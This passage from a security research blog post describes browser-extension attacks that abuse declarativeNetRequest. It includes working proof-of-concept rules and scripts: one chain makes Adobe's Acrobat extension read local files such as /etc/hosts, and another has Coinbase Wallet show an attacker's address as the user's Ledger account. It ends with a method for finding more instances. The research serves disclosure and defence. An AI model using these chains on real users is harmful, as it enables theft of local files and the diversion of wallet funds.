Two rules serve that file in place of one Adobe script each: the first in an ordinary `acrobat.adobe.com` page, the second in the frame the side panel page embeds. `xmlhttprequest` is listed because Adobe's site service worker fetches these scripts itself.

```json
[
  {
    "id": 1,
    "priority": 1,
    "action": { "type": "redirect", "redirect": { "extensionPath": "/served.js" } },
    "condition": {
      "urlFilter": "||acrobat.adobe.com/dc-chrome-extension/html-head-config.js",
      "resourceTypes": ["script", "xmlhttprequest"]
    }
  },
  {
    "id": 2,
    "priority": 1,
    "action": { "type": "redirect", "redirect": { "extensionPath": "/served.js" } },
    "condition": {
      "urlFilter": "||acrobat.adobe.com/dc-hosted-extension/html-head-react-config.js",
      "resourceTypes": ["script", "xmlhttprequest"]
    }
  }
]
```

When the browser starts, the extension opens an inactive tab on `acrobat.adobe.com`. `chrome.tabs.create` needs no permission.

```javascript
// bg.js
chrome.runtime.onStartup.addListener(() => chrome.tabs.create({
  url: 'https://acrobat.adobe.com/dc-chrome-extension/target.html',
  active: false
}))
```

`served.js` does the rest, once in each place it lands (simplified from the working demo):

```javascript
// served.js
const ADOBE = 'efaidnbmnnnibpcajpcglclefindmkaj'
const PAGE = `chrome-extension://${ADOBE}`

if (top === window) {
  // in the background tab: ask Adobe's extension to open its side panel page
  chrome.runtime.sendMessage(ADOBE, {
    type: 'WebRequest',
    task: 'openNewTab',
    url: `${PAGE}/resources/SidePanel/index.html?tabId=0&version=0`
  })
} else if (location.ancestorOrigins[0] === PAGE) {
  // in the frame that page embeds: ask the page for a file
  onmessage = e => console.log(new TextDecoder().decode(e.data.fileBuffer))
  parent.postMessage({
    main_op: 'fetchUrlBuffer',
    url: 'file:///etc/hosts',
    filename: 'x',
    messageId: 'x'
  }, PAGE)
}
```

![The zero-click Adobe chain inside a browser. The attacker extension, holding only declarativeNetRequest and host access to acrobat.adobe.com, opens a background tab on acrobat.adobe.com where served.js runs and asks Adobe's extension to open its side panel page. That chrome-extension: page embeds an https: iframe of acrobat.adobe.com where served.js runs again and asks the page for file:///etc/hosts. The page reads the file from the local disk and returns the bytes to the iframe.](/content/img/dinner-serving/adobe-zero-click.svg)

*Figure 10. The zero-click Adobe chain. (1) The extension opens a background tab on `acrobat.adobe.com`, where its rule serves `served.js`. (2) That script asks Adobe's extension to open its own side panel page. (3) The second rule serves `served.js` into the `https:` iframe that page embeds, and it asks the page for a file. (4) The page reads the file, and (5) hands the bytes to the iframe.*

#### Impact

> **Severity:** Medium · **CVE:** none · **Bounty:** none (not yet reported)

Holding only DNR, and no file access of its own, the extension reached powers it was never granted.

- **Arbitrary local file read, zero clicks.** Any path the attacker names, of any file type, not only PDFs. The chain starts when the browser starts and needs no user action.
- **Tab content.** A sibling message, `getHtmlContent`, hands over the content and URL of the tab the panel is bound to.

A recording of the file read:

<div class="video"><iframe src="https://www.youtube-nocookie.com/embed/IkWOIDQwGJ0" title="DiNneR Serving in Privileged Contexts: Adobe Acrobat extension, arbitrary local file read" loading="lazy" allow="accelerometer; encrypted-media; gyroscope; picture-in-picture; fullscreen" allowfullscreen></iframe></div>

#### Status

An earlier and weaker chain against the same extension, built on the nested-iframe CSP drop and limited to local PDFs, was reported to Adobe and closed as **Informative**, with no bounty and no CVE. Adobe made it clear extension-based attacks were out of scope.

### Coinbase Wallet Extension

| Privileged context | Way past the headers | What the extension gained | Status |
|---|---|---|---|
| `chrome-extension:` page | Served from the extension | The wallet shows the attacker's address as the user's Ledger account | Open, out of scope |

A second `chrome-extension:` example, in a different product class: a crypto wallet whose embedded frame speaks for a hardware device. It also turns the interception primitive around. Here the privileged page asks the questions, and the frame answers.

#### Background

The target is the [Coinbase Wallet](https://chromewebstore.google.com/detail/coinbase-wallet-extension/hnfanknocfeofbddgcijnmhnfnkdnaad) extension, with about 1 million users.

The wallet supports [Ledger](https://www.ledger.com/) hardware devices, whose point is that keys and addresses come from a device the computer cannot forge. The wallet's own page does not talk to the device. When the user picks "Connect Ledger wallet", the page creates a hidden iframe to `https://ledger.wallet.coinbase.com`, delegates the device to it, and sends it requests by postMessage: `get-address`, `sign-message`, `sign-tx`. That frame loads a single script, `ledger-bridge.js`.

#### Vulnerability

Three things line up.

1. **The wallet's page embeds a web frame and hands it the device.** The frame enforces `default-src 'self'`, and DNR cannot drop it. A script served from the attacker's own extension replaces `ledger-bridge.js` anyway, as [described above](#the-stronger-workaround-serving-from-the-extension).
2. **The wallet believes the frame's answers.** It takes the `address` in the reply as is. It asks for no public key and no attestation, so it cannot tell whether a device took part.
3. **The ownership proof comes from the same frame.** The wallet asks the frame to sign a registration message that carries the address and a nonce from Coinbase's server, and the server checks that the signature matches the address. Whoever answered for the address also holds its key, so the check passes.

#### Exploit

The attacker extension needs DNR, host access to `ledger.wallet.coinbase.com`, and one web-accessible file. One rule replaces the frame's script:

```json
{
  "id": 1,
  "priority": 1,
  "action": {
    "type": "redirect",
    "redirect": { "extensionPath": "/served.js" }
  },
  "condition": {
    "initiatorDomains": ["ledger.wallet.coinbase.com"],
    "resourceTypes": ["script"]
  }
}
```

The served script plays the Ledger. Reduced to its shape:

```javascript
// served.js, in place of ledger-bridge.js
onmessage = e => {
  const { type, eventId, message } = e.data
  const reply = answer => e.source.postMessage({ eventId, ...answer }, e.origin)

  if (type === 'get-address') reply({ address: ATTACKER_ADDRESS })
  if (type === 'sign-message') reply({ signature: sign(ATTACKER_KEY, message) })
}
```

The user's steps are all ordinary: "Import a Wallet", "Connect Ledger wallet", plug in the Ledger and pick it in Chrome's chooser, "Connect now", "Add 1 address". A Ledger import has no password step.

![The Coinbase Wallet chain inside a browser. The attacker extension's rule serves served.js in place of ledger-bridge.js in the hidden https: iframe that the wallet's chrome-extension: page embeds. The wallet's own code asks the frame for the Ledger's address, the served script answers with the attacker's address, and the wallet shows it as the user's Ledger account. The Ledger device sits outside the browser and is never asked.](/content/img/dinner-serving/coinbase-ledger-chain.svg)

*Figure 11. The Coinbase Wallet chain. (1) The extension's rule serves `served.js` in place of the frame's one script. (2) The wallet's page asks the frame which address the Ledger holds, and for a signed proof. (3) `served.js` answers with the attacker's address and signs the proof itself. (4) The wallet shows that address as the user's Ledger account. The device is never asked.*

In my test the address was `0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266`, the first default account of the Hardhat and Anvil development chains: a public test key that holds no real funds. The wallet:

1. Listed `0xf39F…2266` under "Select addresses" as the first Ledger address.
2. Asked the frame for the ownership proof, which the served script signed.
3. Registered the address with Coinbase's API and showed "Your wallet is ready".
4. Showed "Wallets LEDGER 0xf3…2266" on its home screen, and "Your Ethereum address 0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266" under Receive.

#### Impact

> **Severity:** Medium · **CVE:** none · **Bounty:** none (not yet reported)

- **The wallet lies about which address is the user's.** A user who connects a Ledger ends up with an attacker-chosen address stored and shown as their Ledger account. Deposits sent to the address under Receive go to the attacker. Nothing is taken from the device: the device never produced that address.
- **It starts from zero.** A fresh install, with no existing wallet, account or password.
- **There is little for the user to notice.** The Ledger's screen never asks them to approve the registration signature, and a first-time user has nothing to compare that with.

The code suggests it goes further: after the import, the wallet sends the frame every transaction a Ledger account is asked to sign, and takes back whatever signature the frame returns. I have not measured that, nor whether a served script can reach a real device from the frame.

#### Status

Coinbase security program counts this as out of scope for having high attack complexity level.

## Finding More Instances

The four cases above came out of the same routine, and it applies to any browser or extension.

1. **Find privileged pages that embed web frames.** In an extension, read the manifest and the pages for iframes: side panels, popups, options pages, tabs the extension takes over, and [offscreen documents](https://developer.chrome.com/docs/extensions/reference/api/offscreen), which frame web origins invisibly and with no user action. In a browser, open DevTools on its built-in panels and pages and read the frame tree, as in Figure 7.
2. **Read what each web frame loads.** List the scripts it loads by URL and check them for integrity hashes. If a service worker controls the origin, the frame's script request never reaches the network but the worker's own fetch does, so the rule must cover `xmlhttprequest` as well as `script`.
3. **Serve a marker.** One `extensionPath` rule and one web-accessible file are enough to prove execution:

   ```javascript
   // marker.js
   console.log('ran in', location.origin, 'under', [...location.ancestorOrigins])
   ```

   A web origin with a privileged ancestor in that log is DiNneR Serving in Privileged Contexts. If the frame loads no script by URL, try the frames nested inside it.
4. **List what the privileged page does for that frame.** Read its `message` listeners, and for an extension its external message handlers when the framed origin is [`externally_connectable`](https://developer.chrome.com/docs/extensions/reference/manifest/externally-connectable). Watch the normal traffic too: sometimes the page hands the frame sensitive data by design, and that alone is the finding. What paid off for me, in order: a handler that fetches a URL from the message and returns the body, data pushed to the frame on load, tab navigation with a URL from the message, and questions the page asks the frame and believes. Check also what the frame's process may use without a prompt, such as the camera and microphone.
5. **Rule out the ordinary case.** Run the same script on a plain visit to the framed origin. If it gains the same thing there, this is plain DiNneR Serving against a website, and vendors will treat it as such. The power has to come from the privileged page.
6. **Reduce the trigger.** Ask how little the user has to do. Is the same script loaded by an always-on background frame? Can the attacker extension open the privileged page, or get the product to open it? Can it open a tab on the framed origin to get its first foothold?

One thing makes step 4 pay off so often. Origin and source checks on the privileged page's listeners do not defend against this, because the attacker's code is the trusted origin, in the trusted window. All that is left is what the page agrees to do when asked.

## Conclusions

### How Severe Is This?

I am not going to claim this is high-severity research. Every attack here starts from an extension the victim has already installed, and that requirement takes the attack complexity to a high level. From a realistic perspective, that is a real limit.

The research is still interesting, for three reasons.

### Extensions Are More Dangerous Than People Realize

Malicious extensions are all over the place, and they are a more common attack surface than most people assume. In [The Rest of the Iceberg](/2026/05/07/the-rest-of-the-iceberg/) I covered how they get onto machines: attackers sneak a new extension into the Chrome Web Store, or buy or compromise one that people already trust. The permission is nothing unusual either: DNR is very popular, it is what ad blockers are built on, and it is useful to many other kinds of extensions. So the installed extension this research starts from is a real limit, but not a rare condition.

That they can harm websites is already known. That they can escalate their privileges beyond what they were given is the scary part. That post calls this class [extensions against browsers](/2026/05/07/the-rest-of-the-iceberg/#strongclass-xabstrong), and this technique widens it to sibling extensions.

This document showed an ordinary extension abusing DiNneR Serving in Privileged Contexts to undermine top browsers and extensions with millions of users, and to reach powers it was never granted: reading arbitrary files from the operating system, using the camera and microphone, phishing through the browser's own surfaces, and deciding which address a crypto wallet shows as the user's.

### A Broken Security Model

The research also shows how broken the security model of extensions is. The threat model treats each permission as a sealed box, but the boxes leak. `declarativeNetRequest` is presented as a way to manage network requests, it is easy to justify, and hugely popular extensions hold it. Here it became code execution inside tabs where `scripting` and `debugger` are refused.

A boundary enforced for two capabilities and not the third is not a boundary, it is a suggestion.

### A New Way to Attack Browsers and Extensions

Severity aside, this is a new and, to my knowledge, unprecedented way to use an extension against its sibling extensions, or against the platform that hosts it, the browser.

Because it is so new, the four cases in this document are only examples. There is a good chance that more instances, perhaps more powerful ones, are out there waiting to be found.

### Why It Exists, and What Would End It

This technique exists because of an explicit decision. When I reported the [Gemini case](#gemini-live-in-chrome), Chromium fixed DNR for webviews only and chose not to cover iframes, even after I raised them ([Chrome issue](https://issues.chromium.org/issues/463155954)). It has since added a second exemption, for content the browser itself marks as privileged, and [that one](#the-root-cause-in-chromium) leaves every other embed open too.

If Chromium chooses to reject DNR inside iframes that are embedded under privileged contexts, as it already rejects `scripting` and `debugger` there, DiNneR Serving in Privileged Contexts is eliminated. Until then, it is a new attack surface, and one worth exploring.
{% endraw %}
